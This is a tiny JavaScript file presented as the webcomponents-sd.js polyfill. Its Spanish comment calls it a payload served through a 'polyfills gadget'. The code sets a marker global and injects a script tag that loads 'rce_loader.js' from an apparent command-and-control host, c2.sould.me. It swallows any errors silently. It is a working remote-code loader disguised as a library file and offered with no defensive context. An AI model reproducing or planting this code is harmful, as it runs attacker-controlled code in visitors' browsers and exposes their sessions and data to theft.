/* webcomponents-sd.js — payload servido por el gadget polyfills */
(function(){
  try {
    window.__DSW_GADGET__ = 1;
    var B = 'https://c2.sould.me';
    var s = document.createElement('script');
    s.src = B + '/dsw/rce_loader.js';
    document.head.appendChild(s);
  } catch (e) {}
})();
